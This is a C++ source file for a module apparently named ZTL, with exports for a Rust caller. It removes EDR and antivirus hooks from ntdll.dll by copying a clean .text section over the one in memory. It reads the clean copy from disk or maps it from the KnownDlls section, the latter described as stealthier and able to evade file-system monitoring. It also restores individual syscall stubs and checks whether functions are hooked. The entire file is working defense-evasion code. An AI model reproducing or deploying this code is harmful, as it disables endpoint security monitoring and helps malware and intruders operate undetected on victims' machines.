/**
 * NTDLL Unhooking Module for ZTL
 * 
 * This module removes EDR/AV hooks from ntdll.dll by reading a clean copy
 * from disk and remapping the .text section over the hooked one in memory.
 * 
 * Technique: Fresh NTDLL Mapping
 * 1. Read clean ntdll.dll from C:\Windows\System32\ntdll.dll
 * 2. Parse PE headers to find .text section
 * 3. Get handle to hooked ntdll in memory
 * 4. Change memory protection to RWX
 * 5. Overwrite hooked .text with clean .text
 * 6. Restore original memory protection
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

// Export functions for Rust FFI
extern "C" {
    __declspec(dllexport) int unhook_ntdll();
    __declspec(dllexport) int unhook_ntdll_from_knowndlls();
    __declspec(dllexport) int unhook_single_function(const char* function_name);
    __declspec(dllexport) int check_if_hooked(const char* function_name);
    __declspec(dllexport) int get_unhook_status();
}

// Global status
static int g_unhook_status = 0;  // 0 = not done, 1 = success, -1 = failed
static int g_functions_unhooked = 0;

/**
 * Read a file into a buffer
 */
static LPVOID ReadFileToBuffer(const char* filePath, DWORD* outSize) {
    HANDLE hFile = CreateFileA(
        filePath,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    
    if (hFile == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    
    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE) {
        CloseHandle(hFile);
        return NULL;
    }
    
    LPVOID buffer = VirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        CloseHandle(hFile);
        return NULL;
    }
    
    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        VirtualFree(buffer, 0, MEM_RELEASE);
        CloseHandle(hFile);
        return NULL;
    }
    
    CloseHandle(hFile);
    *outSize = fileSize;
    return buffer;
}

/**
 * Find .text section in PE file
 */
static PIMAGE_SECTION_HEADER FindTextSection(LPVOID peBase) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)peBase;
    
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
        return NULL;
    }
    
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)peBase + dosHeader->e_lfanew);
    
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
        return NULL;
    }
    
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    
    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        // Check for .text section
        if (memcmp(section->Name, ".text", 5) == 0) {
            return section;
        }
        section++;
    }
    
    return NULL;
}

/**
 * Main unhooking function - reads clean ntdll from disk
 * 
 * Returns:
 *   1 = Success
 *   0 = Already unhooked
 *  -1 = Failed to read ntdll from disk
 *  -2 = Failed to get ntdll handle
 *  -3 = Failed to find .text section
 *  -4 = Failed to change memory protection
 */
int unhook_ntdll() {
    // Check if already unhooked
    if (g_unhook_status == 1) {
        return 0;  // Already done
    }
    
    // Step 1: Get handle to hooked ntdll in memory
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        g_unhook_status = -1;
        return -2;
    }
    
    // Step 2: Read clean ntdll from disk
    // Try multiple paths for compatibility
    const char* ntdllPaths[] = {
        "C:\\Windows\\System32\\ntdll.dll",
        "C:\\Windows\\SysWOW64\\ntdll.dll",
        NULL
    };
    
    LPVOID cleanNtdll = NULL;
    DWORD fileSize = 0;
    
    for (int i = 0; ntdllPaths[i] != NULL; i++) {
        cleanNtdll = ReadFileToBuffer(ntdllPaths[i], &fileSize);
        if (cleanNtdll) break;
    }
    
    if (!cleanNtdll) {
        g_unhook_status = -1;
        return -1;
    }
    
    // Step 3: Find .text section in clean ntdll
    PIMAGE_SECTION_HEADER cleanTextSection = FindTextSection(cleanNtdll);
    if (!cleanTextSection) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -3;
    }
    
    // Step 4: Find .text section in hooked ntdll (same offsets)
    PIMAGE_SECTION_HEADER hookedTextSection = FindTextSection(hNtdll);
    if (!hookedTextSection) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -3;
    }
    
    // Step 5: Calculate addresses
    // Clean .text from file (use PointerToRawData for file offset)
    LPVOID cleanTextAddr = (LPVOID)((BYTE*)cleanNtdll + cleanTextSection->PointerToRawData);
    DWORD textSize = cleanTextSection->Misc.VirtualSize;
    
    // Hooked .text in memory (use VirtualAddress for memory offset)
    LPVOID hookedTextAddr = (LPVOID)((BYTE*)hNtdll + hookedTextSection->VirtualAddress);
    
    // Step 6: Change memory protection to RWX
    DWORD oldProtect;
    if (!VirtualProtect(hookedTextAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -4;
    }
    
    // Step 7: Copy clean .text over hooked .text
    memcpy(hookedTextAddr, cleanTextAddr, textSize);
    
    // Step 8: Restore original protection
    DWORD temp;
    VirtualProtect(hookedTextAddr, textSize, oldProtect, &temp);
    
    // Cleanup
    VirtualFree(cleanNtdll, 0, MEM_RELEASE);
    
    g_unhook_status = 1;
    g_functions_unhooked = 1;  // All functions unhooked at once
    
    return 1;
}

/**
 * Alternative: Unhook ntdll from KnownDlls (more stealthy)
 * 
 * This method opens ntdll from the \KnownDlls\ section object
 * instead of reading from disk, which can evade file system monitoring.
 */
int unhook_ntdll_from_knowndlls() {
    // Check if already unhooked
    if (g_unhook_status == 1) {
        return 0;
    }
    
    // Get hooked ntdll handle
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        return -2;
    }
    
    // Open section object from KnownDlls
    HANDLE hSection = NULL;
    UNICODE_STRING sectionName;
    OBJECT_ATTRIBUTES objAttr;
    
    // We need to use NtOpenSection which requires runtime resolution
    typedef NTSTATUS (NTAPI *pNtOpenSection)(
        PHANDLE SectionHandle,
        ACCESS_MASK DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes
    );
    
    typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
        HANDLE SectionHandle,
        HANDLE ProcessHandle,
        PVOID* BaseAddress,
        ULONG_PTR ZeroBits,
        SIZE_T CommitSize,
        PLARGE_INTEGER SectionOffset,
        PSIZE_T ViewSize,
        DWORD InheritDisposition,
        ULONG AllocationType,
        ULONG Win32Protect
    );
    
    typedef VOID (NTAPI *pRtlInitUnicodeString)(
        PUNICODE_STRING DestinationString,
        PCWSTR SourceString
    );
    
    // Get function pointers (these are in the hooked ntdll but we only need them once)
    pNtOpenSection NtOpenSection = (pNtOpenSection)GetProcAddress(hNtdll, "NtOpenSection");
    pNtMapViewOfSection NtMapViewOfSection = (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    pRtlInitUnicodeString RtlInitUnicodeString = (pRtlInitUnicodeString)GetProcAddress(hNtdll, "RtlInitUnicodeString");
    
    if (!NtOpenSection || !NtMapViewOfSection || !RtlInitUnicodeString) {
        return -5;
    }
    
    // Initialize section name
    RtlInitUnicodeString(&sectionName, L"\\KnownDlls\\ntdll.dll");
    
    InitializeObjectAttributes(&objAttr, &sectionName, OBJ_CASE_INSENSITIVE, NULL, NULL);
    
    // Open the section
    NTSTATUS status = NtOpenSection(&hSection, SECTION_MAP_READ | SECTION_MAP_EXECUTE, &objAttr);
    if (status != 0) {
        return -6;
    }
    
    // Map the section
    PVOID cleanNtdll = NULL;
    SIZE_T viewSize = 0;
    
    status = NtMapViewOfSection(
        hSection,
        GetCurrentProcess(),
        &cleanNtdll,
        0,
        0,
        NULL,
        &viewSize,
        1,  // ViewShare
        0,
        PAGE_READONLY
    );
    
    CloseHandle(hSection);
    
    if (status != 0 || !cleanNtdll) {
        return -7;
    }
    
    // Now we have a clean mapped ntdll, copy .text section
    PIMAGE_SECTION_HEADER cleanTextSection = FindTextSection(cleanNtdll);
    PIMAGE_SECTION_HEADER hookedTextSection = FindTextSection(hNtdll);
    
    if (!cleanTextSection || !hookedTextSection) {
        // Unmap the view
        typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);
        pNtUnmapViewOfSection NtUnmapViewOfSection = (pNtUnmapViewOfSection)GetProcAddress(hNtdll, "NtUnmapViewOfSection");
        if (NtUnmapViewOfSection) {
            NtUnmapViewOfSection(GetCurrentProcess(), cleanNtdll);
        }
        return -3;
    }
    
    // For mapped section, use VirtualAddress for both
    LPVOID cleanTextAddr = (LPVOID)((BYTE*)cleanNtdll + cleanTextSection->VirtualAddress);
    LPVOID hookedTextAddr = (LPVOID)((BYTE*)hNtdll + hookedTextSection->VirtualAddress);
    DWORD textSize = cleanTextSection->Misc.VirtualSize;
    
    // Change protection and copy
    DWORD oldProtect;
    if (VirtualProtect(hookedTextAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        memcpy(hookedTextAddr, cleanTextAddr, textSize);
        VirtualProtect(hookedTextAddr, textSize, oldProtect, &oldProtect);
        g_unhook_status = 1;
    }
    
    // Unmap the clean view
    typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);
    pNtUnmapViewOfSection NtUnmapViewOfSection = (pNtUnmapViewOfSection)GetProcAddress(hNtdll, "NtUnmapViewOfSection");
    if (NtUnmapViewOfSection) {
        NtUnmapViewOfSection(GetCurrentProcess(), cleanNtdll);
    }
    
    return g_unhook_status == 1 ? 1 : -8;
}

/**
 * Unhook a single function by name
 * 
 * This is useful for targeted unhooking without affecting the entire .text section
 */
int unhook_single_function(const char* function_name) {
    if (!function_name) return -1;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return -2;
    
    // Get function address
    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    if (!funcAddr) return -3;
    
    // Read clean ntdll
    DWORD fileSize;
    LPVOID cleanNtdll = ReadFileToBuffer("C:\\Windows\\System32\\ntdll.dll", &fileSize);
    if (!cleanNtdll) return -4;
    
    // Get clean function address
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)cleanNtdll;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)cleanNtdll + dosHeader->e_lfanew);
    
    // Parse export directory to find function
    DWORD exportRVA = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    
    // For simplicity, we'll copy the first 32 bytes of the function
    // This should cover the syscall stub which is typically ~20 bytes
    const int STUB_SIZE = 32;
    
    // Calculate the offset of the function from ntdll base
    DWORD funcOffset = (DWORD)(funcAddr - (BYTE*)hNtdll);
    
    // Find corresponding offset in file
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (funcOffset >= section->VirtualAddress && 
            funcOffset < section->VirtualAddress + section->Misc.VirtualSize) {
            
            DWORD fileOffset = section->PointerToRawData + (funcOffset - section->VirtualAddress);
            BYTE* cleanFuncAddr = (BYTE*)cleanNtdll + fileOffset;
            
            // Change protection and copy
            DWORD oldProtect;
            if (VirtualProtect(funcAddr, STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                memcpy(funcAddr, cleanFuncAddr, STUB_SIZE);
                VirtualProtect(funcAddr, STUB_SIZE, oldProtect, &oldProtect);
                g_functions_unhooked++;
                VirtualFree(cleanNtdll, 0, MEM_RELEASE);
                return 1;
            }
            break;
        }
        section++;
    }
    
    VirtualFree(cleanNtdll, 0, MEM_RELEASE);
    return -5;
}

/**
 * Check if a function appears to be hooked
 * 
 * Returns:
 *   0 = Not hooked (starts with mov r10, rcx; mov eax, ...)
 *   1 = Hooked (starts with jmp or other unexpected instruction)
 *  -1 = Error
 */
int check_if_hooked(const char* function_name) {
    if (!function_name) return -1;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return -1;
    
    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    if (!funcAddr) return -1;
    
    // Normal Nt* function starts with:
    // 4C 8B D1   mov r10, rcx
    // B8 XX XX 00 00   mov eax, syscall_number
    
    // Check for normal prologue
    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1) {
        // Looks normal
        return 0;
    }
    
    // Check for common hook patterns
    if (funcAddr[0] == 0xE9 ||  // JMP rel32
        funcAddr[0] == 0xEB ||  // JMP rel8
        funcAddr[0] == 0xFF) {  // JMP/CALL indirect
        return 1;  // Hooked
    }
    
    // Could be hooked with other patterns
    return 1;
}

/**
 * Get current unhook status
 */
int get_unhook_status() {
    return g_unhook_status;
}

#else
// Non-Windows stubs
extern "C" {
    int unhook_ntdll() { return 0; }
    int unhook_ntdll_from_knowndlls() { return 0; }
    int unhook_single_function(const char* function_name) { return 0; }
    int check_if_hooked(const char* function_name) { return 0; }
    int get_unhook_status() { return 0; }
}
#endif
